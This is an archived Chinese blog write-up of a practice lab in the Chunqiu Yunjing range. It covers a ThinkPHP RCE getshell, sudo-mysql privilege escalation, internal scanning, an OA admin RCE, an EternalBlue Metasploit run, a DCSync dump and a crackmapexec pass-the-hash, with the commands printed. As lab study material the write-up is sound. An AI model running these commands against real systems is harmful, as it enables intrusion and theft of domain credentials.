---
title: 春秋云境靶场记录-Initial
author: zysgmzb
blog_name: zysgmzb's BLOG - zys的小站
blog_url: https://zysgmzb.club/
source_url: https://zysgmzb.club/index.php/archives/229
published_at: '2023-05-15'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- WriteUp
- 学习文章
summary: 好贵 先扫目录，发现一个robots.txt，但是里面没什么东西 再扫端口 可以发现扫出一个thinkphp5.0.23的rce，工具一键getshell
license: 版权归原作者所有
content_hash: sha256:0823d59a8dffc6cc9fdd214ea07cb60f9d2137692129012a6f204d75efeab258
---

> **原文标题**：春秋云境靶场记录-Initial
> **作者 / 博客**：zysgmzb（[zysgmzb's BLOG - zys的小站](https://zysgmzb.club/)）
> **原文链接**：<https://zysgmzb.club/index.php/archives/229>
> **发布日期**：2023-05-15 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> 好贵

![](./images/01.webp)

先扫目录，发现一个robots.txt，但是里面没什么东西

再扫端口

![](./images/02.webp)

可以发现扫出一个thinkphp5.0.23的rce，工具一键getshell成功

![](./images/03.webp)

蚁剑连接发现是www-data权限，sudo -l发现可以sudo免密使用mysql命令，就可以去gtfobins上找一句话提权

![](./images/04.webp)

拿到flag01

蚁剑传一个fscan上去扫一下内网，结果如下

```
172.22.1.15:80 open
172.22.1.15:22 open
172.22.1.18:3306 open
172.22.1.21:445 open
172.22.1.18:445 open
172.22.1.2:445 open
172.22.1.21:139 open
172.22.1.18:139 open
172.22.1.2:139 open
172.22.1.21:135 open
172.22.1.18:135 open
172.22.1.2:135 open
172.22.1.18:80 open
172.22.1.2:88 open
[*] NetInfo:
[*]172.22.1.21
   [->]XIAORANG-WIN7
   [->]172.22.1.21
[*] NetInfo:
[*]172.22.1.18
   [->]XIAORANG-OA01
   [->]172.22.1.18
[*] NetInfo:
[*]172.22.1.2
   [->]DC01
   [->]172.22.1.2
[+] 172.22.1.21 MS17-010    (Windows Server 2008 R2 Enterprise 7601 Service Pack 1)
[*] 172.22.1.2  (Windows Server 2016 Datacenter 14393)
[*] WebTitle: http://172.22.1.15        code:200 len:5578   title:Bootstrap Material Admin
[*] NetBios: 172.22.1.2      [+]DC DC01.xiaorang.lab             Windows Server 2016 Datacenter 14393
[*] NetBios: 172.22.1.18     XIAORANG-OA01.xiaorang.lab          Windows Server 2012 R2 Datacenter 9600
[*] NetBios: 172.22.1.21     XIAORANG-WIN7.xiaorang.lab          Windows Server 2008 R2 Enterprise 7601 Service Pack 1
[*] WebTitle: http://172.22.1.18        code:302 len:0      title:None 跳转url: http://172.22.1.18?m=login
[*] WebTitle: http://172.22.1.18?m=login code:200 len:4012   title:信呼协同办公系统
[+] http://172.22.1.15 poc-yaml-thinkphp5023-method-rce poc1
```

可以发现172.22.1.21存在ms17010，172.22.1.18是一个信呼协同办公系统，这估计就是剩下两部分flag了

frp+proxyfier做个全局代理先，直接连上

![](./images/05.webp)

版本是v2.2.8，可以搜到有个后台rce的洞 --> <https://blog.csdn.net/solitudi/article/details/118675321> ，弱口令admin:admin123先登录

直接抄抄改改大哥的exp去getshell，还是system权限

![](./images/06.webp)

flag在C:\Users\Administrator\flag

![](./images/07.webp)

ms17010那台机器不出网，proxychains4代理msf打一手永恒之蓝

```
p4 msfconsole
use exploit/windows/smb/ms17_010_eternalblue
set payload windows/x64/meterpreter/bind_tcp_uuid
set RHOSTS 172.22.1.21
run
```

![](./images/08.webp)

然后是DCSync攻击，不是很懂，直接照着打

先拿域内用户的hash值

```
#msf中
load kiwi
kiwi_cmd "lsadump::dcsync /domain:xiaorang.lab /all /csv" exit
```

再用crackmapexec进行哈希传递

```
p4 crackmapexec smb 172.22.1.2 -u administrator -H 10cf89a850fb1cdbe6bb432b859164c8 -d xiaorang.lab -x "whoami"
p4 crackmapexec smb 172.22.1.2 -u administrator -H 10cf89a850fb1cdbe6bb432b859164c8 -d xiaorang.lab -x "type C:\Users\Administrator\flag\flag03.txt"
```

![](./images/09.webp)

结束
